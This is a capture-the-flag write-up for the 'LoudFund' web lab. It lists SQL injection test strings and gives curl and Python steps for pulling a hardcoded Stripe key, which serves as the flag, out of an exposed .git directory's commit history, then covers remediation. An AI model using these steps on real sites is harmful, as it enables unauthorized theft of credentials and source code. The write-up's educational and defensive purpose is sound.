
# LoudFund — Writeup

**Category:** Web / Information Disclosure / Exposed Git Repository  
**Difficulty:** Easy–Medium  
**Flag:** `WEBVERSE{4d237cc3ef511b6711ae89ed9b9b6b8c}`

## 1. Overview

LoudFund is a crowdfunding platform where users can browse different campaigns.

The objective was to investigate the application and recover a sensitive value exposed through a server-side misconfiguration.

The vulnerability was an exposed `.git` directory. By inspecting the repository's commit history, it was possible to recover an earlier version of `config.php` containing the flag.

**Target:**  
`https://c5b3dd93-8469-loudfund-be5ae.mystery-challenges.webverselabs-pro.com/`

## 2. Reconnaissance

The homepage listed several campaigns:

- `hearthstone`
- `aera-one`
- `lumen`
- `tidewatch`
- `brewbyte`
- `fold`

Each campaign was accessible through:

```text
/campaign.php?id=<campaign_name>
```

I initially tested the `id` parameter for SQL injection using common payloads:

```text
hearthstone'
hearthstone'--
' OR '1'='1
' UNION SELECT 1,2,3--
```

These tests did not reveal an obvious SQL injection vulnerability. The application either displayed the normal campaign page or returned `Project not found`.

## 3. Discovering the Exposed Git Repository

Next, I checked for commonly exposed sensitive files and directories.

The following requests revealed that the application's `.git` directory was publicly accessible:

```bash
curl -s https://c5b3dd93-8469-loudfund-be5ae.mystery-challenges.webverselabs-pro.com/.git/HEAD

curl -s https://c5b3dd93-8469-loudfund-be5ae.mystery-challenges.webverselabs-pro.com/.git/config

curl -s https://c5b3dd93-8469-loudfund-be5ae.mystery-challenges.webverselabs-pro.com/.git/logs/HEAD
```

The `.git/HEAD` file contained:

```text
ref: refs/heads/main
```

The `.git/config` file revealed repository metadata:

```ini
[user]
    email = marco@loudfund.example
    name = Marco (deploy)
```

Most importantly, `.git/logs/HEAD` exposed the commit history:

```text
bc4d7f45d7cac7dc8f67e68ee639884cea76bc36 commit (initial): Launch LoudFund
c6c3dd46f38958761435cb325a7d71bf10614255 commit: chore: move Stripe key to env, add .gitignore
```

The second commit message was particularly interesting:

```text
chore: move Stripe key to env, add .gitignore
```

This suggested that a Stripe secret key had previously been hardcoded in the repository and was later moved to an environment variable.

Although the latest version no longer contained the key, the earlier commit could still contain it.

## 4. Recovering Git Objects

Git stores repository data as objects. Each object is identified by its SHA-1 hash and is stored under:

```text
.git/objects/<first-two-hash-characters>/<remaining-hash>
```

For example, the initial commit object could be requested using:

```bash
curl -s \
  https://c5b3dd93-8469-loudfund-be5ae.mystery-challenges.webverselabs-pro.com/.git/objects/bc/4d7f45d7cac7dc8f67e68ee639884cea76bc36 \
  -o initial_commit.z
```

Git objects are zlib-compressed. Decompressing the initial commit revealed its tree hash:

```text
a9123d9f35d335d492fe2c5923fe8fb8b473cd56
```

Walking through that tree revealed the repository's original files:

```text
campaign.php
config.php
includes/lib.php
index.php
robots.txt
static/css/site.css
static/img/*.jpg
```

The original `config.php` was stored as a blob with this hash:

```text
6e3df37ed84c4e671504ee3aaf0e219d8bdcf77e
```

Its corresponding object URL was:

```text
/.git/objects/6e/3df37ed84c4e671504ee3aaf0e219d8bdcf77e
```

## 5. Extracting the Flag

I downloaded the original `config.php` Git object:

```bash
curl -s \
  https://c5b3dd93-8469-loudfund-be5ae.mystery-challenges.webverselabs-pro.com/.git/objects/6e/3df37ed84c4e671504ee3aaf0e219d8bdcf77e \
  -o config_blob.z
```

Since Git objects are zlib-compressed, Python can decompress the blob:

```python
import zlib

with open("config_blob.z", "rb") as f:
    data = zlib.decompress(f.read())

print(data.decode())
```

Alternatively, the object can be fetched and decompressed directly:

```python
import urllib.request
import zlib

url = (
    "https://c5b3dd93-8469-loudfund-be5ae.mystery-challenges.webverselabs-pro.com/"
    ".git/objects/6e/3df37ed84c4e671504ee3aaf0e219d8bdcf77e"
)

data = urllib.request.urlopen(url).read()
print(zlib.decompress(data).decode())
```

The recovered configuration contained:

```php
<?php
// LoudFund configuration
// TODO(marco): move this to an env var before we go live.
$STRIPE_SECRET_KEY = 'WEBVERSE{4d237cc3ef511b6711ae89ed9b9b6b8c}';
$SITE_NAME         = 'LoudFund';
$SUPPORT_EMAIL     = 'hello@loudfund.example';
```

The flag was recovered from the old Stripe secret key.

**Flag:**

```text
WEBVERSE{4d237cc3ef511b6711ae89ed9b9b6b8c}
```

## 6. Why It Worked

The developers had moved the Stripe secret key from the source code into an environment variable in a later commit:

```php
$STRIPE_SECRET_KEY = getenv('STRIPE_SECRET_KEY') ?: '';
```

However, the previous version of `config.php` still existed in Git history.

Because the production server exposed the `.git` directory, an attacker could:

1. Access Git metadata and the commit history.
2. Identify the initial commit.
3. Retrieve its Git tree.
4. Locate the original `config.php` blob.
5. Decompress the blob and recover the hardcoded secret.

Removing a secret from the latest commit does not remove it from previous commits.

## 7. Root Cause

The primary vulnerability was **exposure of the Git repository in the production web root**.

The server allowed unauthenticated access to internal Git metadata and objects through the web server.

This exposed:

- Source code and repository structure.
- Commit history and development metadata.
- Previous versions of configuration files.
- Sensitive credentials that had been removed from the latest source code.

## 8. Remediation

To prevent this vulnerability:

- Never deploy the `.git` directory to a production web root.
- Configure the web server to deny access to hidden files and directories.
- Use environment variables or a dedicated secrets manager for credentials.
- Rotate any secret that has ever been committed to a repository.
- Rewrite Git history when sensitive information is accidentally committed.
- Audit deployment artifacts to ensure development files and metadata are excluded.

Example Apache configuration:

```apache
<DirectoryMatch "/\.git">
    Require all denied
</DirectoryMatch>
```

For Nginx:

```nginx
location ~ /\.git {
    deny all;
    return 404;
}
```

**Important:** Rewriting Git history alone is not sufficient. Any exposed credential must also be rotated because it may already have been retrieved.

## 9. Key Takeaway

An exposed `.git` directory can reveal much more than the current source code. Even when developers remove hardcoded credentials in later commits, Git history may preserve the original secrets.

Always exclude repository metadata from production deployments and rotate credentials that have been exposed.
